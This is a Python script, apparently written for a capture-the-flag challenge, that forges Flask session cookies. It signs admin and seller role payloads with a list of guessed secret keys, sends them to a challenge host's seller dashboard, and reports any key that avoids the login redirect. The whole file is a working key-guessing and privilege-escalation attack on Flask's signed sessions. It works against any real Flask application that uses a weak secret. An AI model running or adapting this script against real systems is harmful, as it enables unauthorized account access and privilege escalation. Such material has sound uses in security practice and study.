import requests
from flask.json.tag import TaggedJSONSerializer
from itsdangerous import URLSafeTimedSerializer

BASE_URL = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

keys_to_test = [
    "",
    "secret",
    "secret_key",
    "NOSJ",
    "nosj",
    "SAFCSP",
    "safcsp",
    "FLAGYARD",
    "flagyard",
    "admin",
    "key",
    "flask",
    "app",
    "supersecret",
    "123456",
    "first_man_standing",
    "FirstManStanding"
]

session_payloads = [
    {"role": "seller", "user": "admin", "activated": True},
    {"role": "seller", "user": "admin"},
    {"role": "admin", "user": "admin"},
    {"user": "admin", "role": "seller", "activated": True},
    {"role": "seller", "activated": True}
]

print("=== TESTING FORGED FLASK SESSION COOKIES ===")
for key in keys_to_test:
    for payload in session_payloads:
        try:
            s = URLSafeTimedSerializer(
                secret_key=key,
                salt='cookie-session',
                serializer=TaggedJSONSerializer(),
                signer_kwargs={'key_derivation': 'hmac', 'digest_method': 'sha1'}
            )
            cookie_val = s.dumps(payload)
            r = requests.get(f"{BASE_URL}/seller/dashboard", cookies={"session": cookie_val}, allow_redirects=False)
            if r.status_code != 302 or r.headers.get("Location") != "../":
                print(f"[+] SUCCESS WITH KEY '{key}' & PAYLOAD {payload} -> Status: {r.status_code}, Location: {r.headers.get('Location')}, Body: {r.text[:150]}")
        except Exception as e:
            pass
